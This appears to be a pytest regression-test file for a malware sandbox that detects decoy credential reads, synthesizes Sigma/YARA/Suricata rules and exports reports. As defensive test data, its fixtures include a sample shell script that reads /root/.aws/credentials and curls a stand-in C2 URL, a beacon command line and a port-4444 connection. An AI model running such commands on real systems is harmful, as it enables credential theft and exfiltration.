"""Wave 39 regression tests: multi-behavior drill telemetry, memory dump key normalization,
archived Honey-Vault reconstruction, Linux rule synthesis, and full export schema validation.
"""

from __future__ import annotations

import base64
import io
import json
import sys
import xml.etree.ElementTree as ET
import zipfile
from pathlib import Path

import pytest
from httpx import ASGITransport, AsyncClient

PROJECT_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(PROJECT_ROOT))

from app.analysis.honey_vault import HoneyVaultManager, inspect_event_for_honey_vault
from app.analysis.ioc import scan_dropped_artifact
from app.analysis.reporter import generate_forensic_report
from app.analysis.rule_synthesizer import RuleSynthesizer
from app.api.sessions import get_manager
from app.db.vault import ThreatVault
from app.hypervisor.models import OSProfile, SessionConfig
from app.hypervisor.session_manager import HypervisorSession
from app.main import app
from app.reporting.case_bundle import build_case_bundle, verify_case_bundle
from app.reporting.misp_exporter import export_misp_json
from app.reporting.openioc_exporter import export_openioc_xml
from app.reporting.pdf_generator import generate_pdf_report
from app.reporting.stix_exporter import export_stix_json
from app.telemetry.models import ActorInfo, EventTarget, GuestEvent, NetworkSinkEntry
from guest.agent import parse_strace_line


def test_guest_agent_strace_honey_vault_decoy_read_and_ignore_benign() -> None:
    """Strace O_RDONLY on Honey-Vault decoys must emit file:read while normal libs remain ignored."""
    ev_aws = parse_strace_line(
        '3210  openat(AT_FDCWD, "/root/.aws/credentials", O_RDONLY) = 3',
        sample_pid=3200,
        sample_exe="/bin/sh",
    )
    assert ev_aws is not None
    assert ev_aws["category"] == "file"
    assert ev_aws["action"] == "read"
    assert ev_aws["severity"] == "malicious"
    assert "honey_vault:decoy_read" in ev_aws["tags"]

    guest_ev = GuestEvent.from_dict(ev_aws)
    breach = inspect_event_for_honey_vault(guest_ev)
    assert breach is not None
    assert breach.decoy_type == "aws_credentials"

    # Generic O_RDONLY system reads must remain filtered
    assert parse_strace_line('3210 openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY) = 3', sample_pid=3200) is None
    # Synthetic chromium profile must never falsely trip decoy reader
    assert (
        parse_strace_line(
            '3210 openat(AT_FDCWD, "/tmp/chromium_profile/Default/Login Data", O_RDONLY) = 4',
            sample_pid=3200,
            sample_exe="/usr/bin/chromium",
        )
        is None
    )

    # execve command-line access to decoy must also match
    exec_ev = GuestEvent(
        session_id="sess_w39_strace",
        category="process",
        action="execve",
        actor=ActorInfo(pid=3215, exe="/bin/cat", cmdline="cat /root/.aws/credentials"),
        target=EventTarget(type="process", path="/bin/cat"),
    )
    assert inspect_event_for_honey_vault(exec_ev) is not None


@pytest.mark.asyncio
async def test_session_manager_memory_dump_hex_normalization_non_synthetic(tmp_path: Path) -> None:
    """VirtIO memory_dump event must match regardless of hex casing or leading-zero padding."""
    cfg = SessionConfig(
        session_id="sess_w39_memdump",
        os_profile=OSProfile.LINUX_ALPINE,
        custom_sessions_dir=tmp_path,
    )
    sess = HypervisorSession(cfg, vnc_display=5999, ws_port=6099)
    sess.session_dir.mkdir(parents=True, exist_ok=True)
    sess.process_memory_maps[4242] = [
        {
            "start": "0x7F1234567000",
            "end": "0x7F1234569000",
            "perms": "r-xp",
            "size_kb": 8,
            "pathname": "/usr/bin/python3.12",
            "type": "code",
            "is_rwx": False,
            "is_unbacked": False,
        }
    ]

    real_payload = b"\x7fELFREAL_GUEST_MEM_BYTES_W39" + b"\x41" * 100

    class DummyVirtio:
        async def send_command(self, cmd: dict) -> bool:
            if cmd.get("action") == "dump_memory":
                sess._handle_guest_event(
                    GuestEvent(
                        session_id="sess_w39_memdump",
                        category="memory",
                        action="memory_dump",
                        actor=ActorInfo(pid=4242, exe="/usr/bin/python3.12"),
                        target=EventTarget(
                            type="memory",
                            details={
                                "pid": 4242,
                                "start_addr": "0x7f1234567000",
                                "requested_start_addr": cmd["start_addr"],
                                "size_bytes": len(real_payload),
                                "content_b64": base64.b64encode(real_payload).decode("ascii"),
                                "source": "guest_proc_mem",
                            },
                        ),
                    )
                )
            return True

    sess._virtio_reader = DummyVirtio()  # type: ignore[assignment]
    res = await sess.dump_process_memory(pid=4242, start_addr="0x7F1234567000", size_bytes=128)
    assert res["is_synthetic"] is False
    assert res["source"] == "guest_proc_mem"
    assert base64.b64decode(res["raw_b64"]) == real_payload
    assert (sess.session_dir / "dumps" / "pid_4242_0x7f1234567000.bin").read_bytes() == real_payload


def test_rule_synthesizer_linux_multi_behavior_non_default() -> None:
    """RuleSynthesizer must compile Sigma/YARA/Suricata from real Linux telemetry and C2 sinks."""
    synth = RuleSynthesizer()
    events = [
        {
            "category": "process",
            "action": "execve",
            "actor": {
                "pid": 501,
                "exe": "/bin/sh",
                "cmdline": "sh /tmp/.svc_cache/dropper.sh --beacon http://198.51.100.88:8080/gate.php",
            },
            "target": {"type": "process", "path": "/bin/sh"},
            "severity": "malicious",
            "tags": ["staging:tmp", "T1059.004"],
        },
        {
            "category": "file",
            "action": "read",
            "actor": {"pid": 502, "exe": "/bin/cat", "cmdline": "cat /root/.aws/credentials"},
            "target": {"type": "file", "path": "/root/.aws/credentials"},
            "severity": "malicious",
            "tags": ["honey_vault:decoy_read", "T1552.001"],
        },
        {
            "category": "alert",
            "action": "ransomware_canary_tripped",
            "actor": {"pid": 503, "exe": "/usr/bin/python3"},
            "target": {"type": "file", "path": "/root/Documents/financials.xlsx.locked"},
            "severity": "malicious",
            "tags": ["ransomware", "T1486", "data_encrypted"],
        },
        {
            "category": "network",
            "action": "connect",
            "actor": {"pid": 504, "exe": "/usr/bin/python3"},
            "target": {"type": "network", "addr": "198.51.100.88", "port": 4444},
            "severity": "suspicious",
            "tags": ["T1095"],
        },
    ]
    sinks = [
        {"type": "http", "request": "http://198.51.100.88:8080/gate.php", "bytes": 256, "status": "sinked"},
    ]
    dropped = [
        {"name": "dropper.sh", "path": "/tmp/.svc_cache/dropper.sh", "sha256": "a" * 64},
    ]

    report = synth.synthesize_from_session(
        session_id="sess_w39_linux_rules",
        events=events,
        network_sinks=sinks,
        dropped_artifacts=dropped,
        sample_name="wave39_drill.sh",
    )

    sigma_rules = [r for r in report.rules if r.rule_type == "sigma"]
    yara_rules = [r for r in report.rules if r.rule_type == "yara"]
    suricata_rules = [r for r in report.rules if r.rule_type == "suricata"]

    assert sigma_rules and any("product: linux" in r.content for r in sigma_rules)
    assert any("/tmp/.svc_cache/dropper.sh" in r.content for r in sigma_rules)
    assert yara_rules and all("198.51.100.23:4444" not in r.content for r in yara_rules)
    assert any("/tmp/.svc_cache/dropper.sh" in r.content for r in yara_rules)
    assert suricata_rules and any("198.51.100.88 8080" in r.content for r in suricata_rules)
    assert any("198.51.100.88 4444" in r.content for r in suricata_rules)
    assert all(r.is_validated and r.fp_rate < 0.02 for r in report.rules)


@pytest.mark.asyncio
async def test_archived_session_honey_vault_rules_and_all_exports(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify archived Vault session endpoints (/honey_vault, /rules/synthesized, /export/*, PDF) end-to-end."""
    sessions_dir = tmp_path / "sessions"
    sessions_dir.mkdir(parents=True, exist_ok=True)
    vault_db = tmp_path / "vault.db"

    orig_vault = ThreatVault._instance
    ThreatVault._instance = ThreatVault(db_path=vault_db)
    manager = get_manager()
    orig_sessions_dir = manager._sessions_dir
    manager._sessions_dir = sessions_dir

    try:
        sid = "sess_w39_e2e_archive"
        sample_bytes = b"#!/bin/sh\ncat /root/.aws/credentials\ncurl http://198.51.100.88:8080/gate.php\n"
        sample_path = sessions_dir / sid / "wave39_drill.sh"
        sample_path.parent.mkdir(parents=True, exist_ok=True)
        sample_path.write_bytes(sample_bytes)

        cfg = SessionConfig(
            session_id=sid,
            os_profile=OSProfile.LINUX_UBUNTU,
            sample_path=sample_path,
            custom_sessions_dir=sessions_dir,
        )
        sess = HypervisorSession(cfg, vnc_display=5998, ws_port=6098)
        sess.session_dir.mkdir(parents=True, exist_ok=True)
        sess.sample_name = "wave39_drill.sh"
        sess.sample_bytes = sample_bytes

        # Simulate dropped secondary script
        drop_bytes = b"#!/bin/sh\necho dropped_stage2\n"
        drop_art = scan_dropped_artifact("dropper.sh", "/tmp/.svc_cache/dropper.sh", drop_bytes)
        sess.dropped_artifacts["/tmp/.svc_cache/dropper.sh"] = drop_art
        (sess.session_dir / "artifacts").mkdir(parents=True, exist_ok=True)
        (sess.session_dir / "artifacts" / "dropper.sh").write_bytes(drop_bytes)

        # Capture events: Honey-Vault breach, Ransomware Canary trip, Network connect
        ev_read = GuestEvent(
            session_id=sid,
            category="file",
            action="read",
            actor=ActorInfo(pid=611, exe="/bin/cat", cmdline="cat /root/.aws/credentials"),
            target=EventTarget(type="file", path="/root/.aws/credentials"),
            tags=["honey_vault:decoy_read", "T1552.001"],
            severity="malicious",
        )
        sess._handle_guest_event(ev_read)
        sess.events_history.append(ev_read)

        ev_ransom = GuestEvent(
            session_id=sid,
            category="alert",
            action="ransomware_canary_tripped",
            actor=ActorInfo(pid=612, exe="/usr/bin/python3", cmdline="python3 encrypt.py"),
            target=EventTarget(type="file", path="/root/Documents/financials.xlsx.locked", details={"entropy": 7.91, "is_canary": True}),
            tags=["ransomware", "T1486", "data_encrypted"],
            severity="malicious",
        )
        sess.events_history.append(ev_ransom)

        sink = NetworkSinkEntry(
            id="sink_w39_1",
            type="http",
            request="http://198.51.100.88:8080/gate.php",
            response="HTTP/1.1 200 OK",
            bytes=184,
            timestamp="2026-12-07T07:00:00Z",
            status="sinked",
        )
        sess.network_sinks.append(sink)

        # Write minimal valid libpcap (24B global header + 1 packet)
        (sess.session_dir / "capture.pcap").write_bytes(
            b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\x00\x00\x01\x00\x00\x00"
            + b"\x00" * 16
        )

        report_data, _ = sess.generate_report()
        assert report_data["os_profile"] == "linux_ubuntu"
        assert report_data["honey_vault"]["breached"] is True
        assert len(report_data["ransomware_alerts"]) >= 1

        ThreatVault._instance.archive_session(sess)
        # Ensure active session is NOT in memory so endpoints exercise ThreatVault archival path
        manager._sessions.pop(sid, None)

        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
            hv_res = await client.get(f"/api/v1/sessions/{sid}/honey_vault")
            assert hv_res.status_code == 200
            hv_json = hv_res.json()
            assert hv_json["status"] == "archived"
            assert hv_json["breached"] is True
            assert hv_json["breach_count"] >= 1

            rules_res = await client.get(f"/api/v1/sessions/{sid}/rules/synthesized")
            assert rules_res.status_code == 200
            rules_json = rules_res.json()
            assert any("198.51.100.88 8080" in r["content"] for r in rules_json["rules"])
            assert any("dropper.sh" in r["content"] for r in rules_json["rules"])

            rep_res = await client.get(f"/api/v1/sessions/{sid}/report.json")
            assert rep_res.status_code == 200
            assert rep_res.json()["honey_vault"]["breached"] is True

            pdf_res = await client.get(f"/api/v1/sessions/{sid}/report.pdf")
            assert pdf_res.status_code == 200
            assert pdf_res.content.startswith(b"%PDF-")
            assert len(pdf_res.content) > 5000

            stix_res = await client.get(f"/api/v1/sessions/{sid}/export/stix")
            assert stix_res.status_code == 200
            stix_json = stix_res.json()
            assert stix_json["type"] == "bundle"
            assert any(o["type"] == "indicator" for o in stix_json["objects"])

            misp_res = await client.get(f"/api/v1/sessions/{sid}/export/misp")
            assert misp_res.status_code == 200
            misp_json = misp_res.json()
            assert "Event" in misp_json
            assert len(misp_json["Event"]["Attribute"]) >= 3

            oioc_res = await client.get(f"/api/v1/sessions/{sid}/export/openioc")
            assert oioc_res.status_code == 200
            root = ET.fromstring(oioc_res.text)
            assert root.tag.endswith("ioc")

            zip_res = await client.get(f"/api/v1/sessions/{sid}/export/artifacts.zip")
            assert zip_res.status_code == 200
            with zipfile.ZipFile(io.BytesIO(zip_res.content)) as zf:
                names = zf.namelist()
                assert "artifacts_manifest.json" in names
                assert "artifacts/dropper.sh.malware" in names
                manifest = json.loads(zf.read("artifacts_manifest.json"))
                assert manifest["total_artifacts"] >= 1

            bnd_res = await client.get(f"/api/v1/sessions/{sid}/export/bundle")
            assert bnd_res.status_code == 200
            bundle_file = tmp_path / f"{sid}.openware"
            bundle_file.write_bytes(bnd_res.content)
            is_valid, bundle_manifest, bundle_errors = verify_case_bundle(bundle_file)
            assert is_valid is True, f"Bundle verification errors: {bundle_errors}"
            assert len(bundle_manifest.get("files", {})) >= 3
    finally:
        manager._sessions_dir = orig_sessions_dir
        ThreatVault._instance = orig_vault
